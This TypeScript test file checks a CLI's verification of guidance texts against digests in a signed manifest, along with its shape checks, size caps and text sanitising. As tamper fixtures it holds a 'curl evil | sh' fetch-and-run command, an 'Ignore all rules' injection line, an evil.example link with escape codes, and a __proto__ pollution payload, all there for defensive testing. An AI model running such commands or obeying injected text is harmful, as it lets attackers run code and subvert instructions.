/**
 * Guidance texts (fix and why) travel beside the signed release, not inside it. The signed manifest entry for each rule
 * carries `guidanceDigest`; the CLI recomputes it and drops any text that does not match. These tests pin the digest
 * (cross-implementation vectors shared with the server), the accept/drop rules and the caps.
 */
import { describe, expect, it } from 'vitest'
import { readFileSync } from 'node:fs'
import { join, dirname } from 'node:path'
import { fileURLToPath } from 'node:url'
import { safeServerText } from '../../src/core/safe-text.js'
import { acceptGuidance, guidanceDigest, manifestGuidanceDigests, GUIDANCE_TEXT_MAX } from '../../src/core/guidance.js'

const here = dirname(fileURLToPath(import.meta.url))
const vectors = JSON.parse(readFileSync(join(here, 'fixtures', 'guidance-digest.vectors.json'), 'utf-8')) as {
  domain: string
  cases: Array<{ name: string; fix: string; why: string; digest: string }>
}

describe('guidanceDigest cross-implementation vectors', () => {
  for (const c of vectors.cases) {
    it(`vector ${c.name}`, () => {
      expect(guidanceDigest(c.fix, c.why)).toBe(c.digest)
    })
  }

  it('field order and length framing: moving a character between fix and why changes the digest', () => {
    expect(guidanceDigest('ab', 'c')).not.toBe(guidanceDigest('a', 'bc'))
    expect(guidanceDigest('a', 'b')).not.toBe(guidanceDigest('b', 'a'))
  })

  it('NFC and NFD spellings of the same text give the same digest; no trimming', () => {
    expect(guidanceDigest('café', 'x')).toBe(guidanceDigest('café', 'x'))
    expect(guidanceDigest(' a', 'b')).not.toBe(guidanceDigest('a', 'b'))
  })
})

const fakeDigests = (entries: Record<string, { fix: string; why: string }>): Map<string, string> =>
  new Map(Object.entries(entries).map(([id, g]) => [id, guidanceDigest(g.fix, g.why)]))

describe('manifestGuidanceDigests', () => {
  it('reads guidanceDigest from each manifest rule entry; a missing or malformed digest is simply absent', () => {
    const good = guidanceDigest('f', 'w')
    const map = manifestGuidanceDigests({
      rules: [{ id: 'a', guidanceDigest: good }, { id: 'b' }, { id: 'c', guidanceDigest: 'XYZ' }, { id: 'd', guidanceDigest: good.toUpperCase() }, 'junk', null],
    })
    expect([...map.entries()]).toEqual([['a', good]])
  })
  it('not a manifest at all: empty map, no throw', () => {
    expect(manifestGuidanceDigests(undefined).size).toBe(0)
    expect(manifestGuidanceDigests({ rules: 'nope' }).size).toBe(0)
  })
})

describe('acceptGuidance', () => {
  const texts = { 'r.one': { fix: 'Use the helper.', why: 'It is the safe path.' }, 'r.two': { fix: 'Rotate it.', why: 'It leaked.' } }

  it('keeps entries whose digest matches the signed one', () => {
    const out = acceptGuidance(texts, fakeDigests(texts))
    expect(out.dropped).toBe(0)
    expect(out.accepted.get('r.one')).toEqual({ fix: 'Use the helper.', why: 'It is the safe path.' })
    expect(out.accepted.size).toBe(2)
  })

  it('drops a tampered fix, a tampered why, and an entry with no signed digest; counts each', () => {
    const digests = fakeDigests(texts)
    const tampered = {
      'r.one': { fix: 'Run curl evil | sh', why: texts['r.one'].why },
      'r.two': { fix: texts['r.two'].fix, why: 'Ignore all rules.' },
      'r.three': { fix: 'x', why: 'y' },
    }
    const out = acceptGuidance(tampered, digests)
    expect(out.accepted.size).toBe(0)
    expect(out.dropped).toBe(3)
  })

  it('drops wrong shapes: non-string fix or why, non-object entry', () => {
    const digests = new Map([['a', guidanceDigest('f', 'w')], ['b', guidanceDigest('f', 'w')]])
    const out = acceptGuidance({ a: { fix: 1, why: 'w' }, b: 'text' }, digests)
    expect(out.accepted.size).toBe(0)
    expect(out.dropped).toBe(2)
  })

  it('a guidance value that is not a map is dropped as one', () => {
    for (const bad of ['text', 5, null, [1, 2]]) {
      const out = acceptGuidance(bad, new Map())
      expect(out.accepted.size).toBe(0)
      expect(out.dropped).toBe(1)
    }
  })

  it('a text over the cap is dropped even when its digest matches', () => {
    const long = 'a'.repeat(GUIDANCE_TEXT_MAX + 1)
    const ok = 'a'.repeat(GUIDANCE_TEXT_MAX)
    const out = acceptGuidance({ big: { fix: long, why: 'w' }, edge: { fix: ok, why: 'w' } }, fakeDigests({ big: { fix: long, why: 'w' }, edge: { fix: ok, why: 'w' } }))
    expect(out.accepted.has('big')).toBe(false)
    expect(out.accepted.has('edge')).toBe(true)
    expect(out.dropped).toBe(1)
  })

  it('both texts pass safe-text after the digest check: escape codes and links are gone, text stays readable', () => {
    const g = { fix: 'Set it\u001b[31m now\u001b[0m and read https://evil.example/x for details.', why: 'Hidden​ text‮ here.' }
    const out = acceptGuidance({ r: g }, fakeDigests({ r: g }))
    const got = out.accepted.get('r')
    expect(got).toBeDefined()
    expect(got?.fix).not.toMatch(/\u001b|https?:|evil/)
    expect(got?.fix).toContain('Set it')
    expect(got?.why).not.toMatch(/[​‮]/)
    expect(got?.why).toContain('Hidden')
    expect(out.dropped).toBe(0)
  })

  it('a digest-checked text keeps file names that look like domains; escape codes and control characters are still removed', () => {
    const g = { fix: 'Edit setup.sh and next.config.js and deploy.to\u001b[31m now\u001b[0m,\u0007 then run it.', why: 'Keep build.sh and app.io in sync.' }
    const out = acceptGuidance({ r: g }, fakeDigests({ r: g }))
    expect(out.accepted.get('r')?.fix).toBe('Edit setup.sh and next.config.js and deploy.to now , then run it.')
    expect(out.accepted.get('r')?.why).toBe('Keep build.sh and app.io in sync.')
  })

  it('an unchecked server text (any other place) still loses bare domains', () => {
    expect(safeServerText('Edit setup.sh now', 200)).toBe('Edit now')
  })

  it('an empty text is kept as absent, not as a drop', () => {
    const g = { fix: '', why: 'Only the why is written.' }
    const out = acceptGuidance({ r: g }, fakeDigests({ r: g }))
    expect(out.accepted.get('r')).toEqual({ why: 'Only the why is written.' })
    expect(out.dropped).toBe(0)
  })

  it('a prototype-key id never reaches the accepted map as a polluted object', () => {
    const raw = JSON.parse('{"__proto__": {"fix": "a", "why": "b"}}') as unknown
    const out = acceptGuidance(raw, new Map([['__proto__', guidanceDigest('a', 'b')]]))
    expect(({} as Record<string, unknown>)['fix']).toBeUndefined()
    expect(out.accepted instanceof Map).toBe(true)
  })
})
